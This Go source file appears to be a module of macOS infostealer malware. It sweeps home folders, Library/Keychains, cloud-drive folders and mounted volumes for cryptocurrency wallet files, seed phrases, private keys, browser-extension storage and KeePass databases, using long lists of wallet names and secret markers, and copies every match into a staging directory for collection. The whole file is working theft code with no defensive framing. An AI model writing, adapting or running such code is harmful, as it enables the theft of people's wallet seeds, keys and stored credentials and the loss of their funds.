package main

import (
	"os"
	"path/filepath"
	"strings"
)

var swSkip = map[string]bool{
	"caches": true, "cache": true, "gpucache": true, "code cache": true, "shadercache": true,
	"node_modules": true, ".git": true, "venv": true, ".venv": true, "crashpad": true,
	"blob_storage": true, "service worker": true, "tmp": true, "logs": true, "crash reports": true, "sentry": true, "cachestorage": true, "scriptcache": true, "webcache": true, "media cache": true, "extensions_crx_cache": true, "dawncache": true, "grshadercache": true,
}

var swExt = map[string]bool{
	".dat": true, ".wallet": true, ".json": true, ".key": true, ".aes": true, ".txt": true,
	".keystore": true, ".seco": true, ".keys": true, ".backup": true, ".bin": true,
	".config": true, ".conf": true, ".db": true, ".sqlite": true, ".plist": true,
}

var swBad = map[string]bool{
	".dylib": true, ".so": true, ".zip": true, ".dmg": true, ".pkg": true, ".pak": true,
	".asar": true, ".node": true, ".map": true, ".svg": true, ".woff": true, ".woff2": true,
	".ttf": true, ".png": true, ".jpg": true, ".jpeg": true, ".gif": true, ".webp": true,
	".ico": true, ".mp4": true, ".icns": true,
}

var swMark = []string{"mnemonic", "seed_", "\"seed\"", "xprv", "ciphertext", "keystore",
	"secretkey", "privatekey", "\"iv\"", "\"salt\"", "encrypted", "wallet"}

var swNames = []string{"fully noded", "horizen sphere", "verge tor", "enjin", "binance web3", "okx app", "bitget app", "trust wallet desktop", "enkrypt", "zelcore", "sequence wallet", "subwallet", "talisman", "alby", "magic eden", "nufi", "gero wallet", "coolwallet", "bitcoin cash node", "bitcoin unlimited", "bitcoin xt", "bitcoin classic", "ravencoin", "firo", "particl", "zano", "beam wallet", "grin", "verus", "armory", "bitcoin armory", "bitcoin abc", "bitcoin sv", "bitcoincash", "bitcoin-cash", "litecoin core", "dogecoin core", "electrumltc", "ethereum", "ethereum wallet", "keystore", "geth", "ledger wallet", "bytecoin", "binance wallet", "zcash", "jaxx liberty", "bitcoin wallet", "paper wallet", "mycrypto", "polkadot", "substrate", "near wallet", "sui wallet", "aptos wallet", "petra wallet", "martian wallet", "pontem wallet", "razor wallet", "spika", "msafe", "tonhub", "openmask", "tonkeeper", "mytonwallet", "metamask wallet", "coinbase wallet", "trust wallet", "bitkeep wallet", "onto wallet", "safe wallet", "crypto.com wallet", "electrum-btc", "electroneum", "electrum-vtc", "electrum-grs", "electroncash", "mnemonic", "seedphrase", "paperwallet", "jaxx", "armory", "bitcoin wallet", "bitcoinwallet", "bitcoin core", "bitcoincore", "bitcoin knots", "monero-gui", "feather wallet", "electrum-ltc", "electrum-bch", "electrum-dash", "mycrypto", "myetherwallet", "copay", "bitcore", "bitpay", "bither", "greenaddress", "blockstream green", "bluewallet", "muun", "samourai", "mycelium", "wasabi", "sparrow", "specter", "liana", "nunchuk", "coinomi", "exodus", "electrum", "atomic", "metamask", "phantom",
	"trust", "okx", "rabby", "guarda", "jaxx", "wasabi", "sparrow", "ledger", "trezor",
	"keplr", "tonkeeper", "backpack", "solflare", "bitkeep", "bitget", "onekey", "imtoken",
	"tokenpocket", "mathwallet", "coin98", "safepal", "zerion", "rainbow", "enkrypt",
	"unisat", "xdefi", "taho", "keystone", "muun", "mycelium", "bluewallet", "samourai",
	"blockstream", "bitbox", "ngrave", "ellipal", "coolwallet", "tangem", "arculus",
	"dcent", "secux", "leap", "cosmostation", "daedalus", "eternl", "lace", "typhon",
	"petra", "suiet", "martian", "pontem", "fewcha", "mytonwallet", "braavos", "argentx",
	"lobstr", "xumm", "galleon", "beet", "onto", "qtum", "waves", "komodo", "verus",
	"zano", "firo", "particl", "ywallet", "zecwallet", "monero", "feather", "cake wallet",
	"bitcoin", "litecoin", "dogecoin", "dashcore", "digibyte", "ravencoin", "verge",
	"chia", "sia-ui", "decred", "stellar", "near", "solana", "sui wallet", "aptos",
	"terra", "cosmos", "polkadot", "kusama", "avalanche", "xverse", "hiro", "leather",
	"asigna", "fordefi", "fireblocks", "wallet.dat", "wallet", "seed", "keystore",
	"keychain", "vault"}

func swSan(s string) string {
	s = strings.ReplaceAll(s, "/", "_")
	s = strings.ReplaceAll(s, ":", "_")
	return s
}

func collectSeedSweep(dst string) {
	h := home()
	roots := []string{}
	for _, d := range []string{"Desktop", "Documents", "Downloads", "Library/Application Support", "Library/Keychains", "iCloud Drive", "Dropbox", "Google Drive"} {
		roots = append(roots, filepath.Join(h, d))
	}
	roots = append(roots, "/Volumes")
	n, total := 0, int64(0)
	for _, r := range roots {
		if _, err := os.Stat(r); err != nil {
			continue
		}
		filepath.WalkDir(r, func(p string, d os.DirEntry, err error) error {
			if err != nil {
				return nil
			}
			if n >= 12000 || total > 120<<20 {
				return filepath.SkipAll
			}
			name := strings.ToLower(d.Name())
			if d.IsDir() {
				if swSkip[name] {
					return filepath.SkipDir
				}
				if strings.HasPrefix(name, ".") {
					return filepath.SkipDir
				}
				if strings.Count(p, "/") > 11 {
					return filepath.SkipDir
				}
				return nil
			}
			ext := strings.ToLower(filepath.Ext(p))
			if swBad[ext] {
				return nil
			}
			lp := strings.ToLower(p)
			nameHit := false
			for _, k := range swNames {
				if strings.Contains(lp, k) {
					nameHit = true
					break
				}
			}
			if !nameHit && (strings.Contains(lp, "local extension settings") || strings.Contains(lp, "sync extension settings") || strings.Contains(lp, "indexeddb")) {
				nameHit = true
			}
			if !nameHit && !keepName(d.Name()) {
				return nil
			}
			st, e := d.Info()
			if e != nil || st.Size() == 0 || st.Size() > 2<<20 {
				return nil
			}
			b, e := os.ReadFile(p)
			if e != nil {
				return nil
			}
			hit := nameHit
			if keepName(d.Name()) || ext == ".ldb" || ext == ".log" || ext == ".sst" {
				hit = true
			}
			if !hit {
				low := strings.ToLower(string(b))
				for _, m := range swMark {
					if strings.Contains(low, m) {
						hit = true
						break
					}
				}
			}
			if !hit {
				return nil
			}
			rel, er := filepath.Rel(r, p)
			if er != nil {
				return nil
			}
			out := filepath.Join(dst, "sweep", swSan(r), rel)
			os.MkdirAll(filepath.Dir(out), 0o755)
			os.WriteFile(out, b, 0o644)
			n++
			total += st.Size()
			return nil
		})
	}
}

var swKeepName = map[string]bool{
	"current": true, "lock": true, "log": true, "log.old": true,
	"wallet.dat": true, "seed.seco": true, "config": true, "keystore": true,
	"vault": true, "vault.json": true, "secrets.json": true, "keyring": true,
	"accounts.json": true, "wallet.json": true, "seed.txt": true, ".vault-key": true, "coinomi_core.sqlite": true,
}

func keepFile(name, ext string) bool {
	ln := strings.ToLower(name)
	if swKeepName[ln] {
		return true
	}
	if strings.HasPrefix(ln, "manifest-") || strings.HasPrefix(ln, "options-") {
		return true
	}
	switch strings.ToLower(ext) {
	case ".ldb", ".sst", ".log", ".kdbx", ".vault", ".seed", ".mnemonic", ".secret", ".wallet", ".dat", ".json", ".key", ".txt", ".aes", ".seco", ".keys", ".db", ".sqlite":
		return true
	}
	return false
}

func copyKeep(src, dst string, _ ...int64) {
	filepath.Walk(src, func(p string, i os.FileInfo, err error) error {
		if err != nil || i == nil {
			return nil
		}
		if i.IsDir() {
			if swSkip[strings.ToLower(i.Name())] {
				return filepath.SkipDir
			}
			return nil
		}
		if !keepFile(i.Name(), filepath.Ext(i.Name())) {
			return nil
		}
		if i.Size() == 0 || i.Size() > 8<<20 {
			return nil
		}
		rel, e := filepath.Rel(src, p)
		if e != nil {
			return nil
		}
		b, e := os.ReadFile(p)
		if e != nil {
			return nil
		}
		out := filepath.Join(dst, rel)
		os.MkdirAll(filepath.Dir(out), 0o755)
		os.WriteFile(out, b, 0o644)
		return nil
	})
}

func walkKeep(dst, src string, _ ...int64) { copyKeep(src, dst) }

func keepName(name string) bool {
	ln := strings.ToLower(name)
	return swKeepName[ln] || strings.HasPrefix(ln, "manifest-") || strings.HasPrefix(ln, "options-")
}
